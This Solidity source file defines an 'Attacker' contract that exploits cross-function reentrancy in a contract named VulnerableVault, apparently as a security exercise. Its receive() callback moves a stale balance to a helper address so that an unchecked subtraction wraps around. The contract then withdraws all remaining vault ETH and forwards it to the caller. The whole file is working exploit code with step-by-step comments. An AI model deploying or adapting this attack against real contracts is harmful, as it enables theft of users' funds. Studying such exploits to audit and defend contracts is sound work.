// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IVault {
    function deposit() external payable;
    function withdraw(uint256 amount) external;
    function transfer(address to, uint256 amount) external;
    function balanceOf(address user) external view returns (uint256);
}

/// @title Attacker
/// @notice Exploits cross-function reentrancy in VulnerableVault.
/// @dev During the first withdraw(), the receive() callback calls transfer() to
///      move the still-stale balance to a helper address. When withdraw() then
///      subtracts again inside unchecked, the attacker's balance wraps around to
///      a huge value, which is then used to drain the rest of the vault.
contract Attacker {
    IVault public vault;
    address public helper;
    bool private inAttack;

    constructor(address _vault, address _helper) {
        vault = IVault(_vault);
        helper = _helper;
    }

    /// @notice Start the attack with a small seed deposit.
    function attack() external payable {
        require(msg.value > 0, "need seed");

        // Seed the vault with a small balance.
        vault.deposit{value: msg.value}();

        // First withdraw triggers the callback and the wrap-around.
        inAttack = true;
        vault.withdraw(msg.value);
        inAttack = false;

        // After wrap-around, balances[attacker] is huge, so the remaining
        // vault ETH can be withdrawn.
        uint256 vaultBal = address(vault).balance;
        if (vaultBal > 0) {
            vault.withdraw(vaultBal);
        }

        // Forward drained funds to the caller.
        (bool ok, ) = msg.sender.call{value: address(this).balance}("");
        require(ok, "send failed");
    }

    /// @notice Callback triggered when the vault sends ETH during withdraw().
    /// @dev Only the first withdraw should reenter. The second withdraw
    ///      (draining the vault) must not reenter again.
    receive() external payable {
        if (!inAttack) return;

        uint256 stale = vault.balanceOf(address(this));
        if (stale > 0) {
            vault.transfer(helper, stale);
        }
    }
}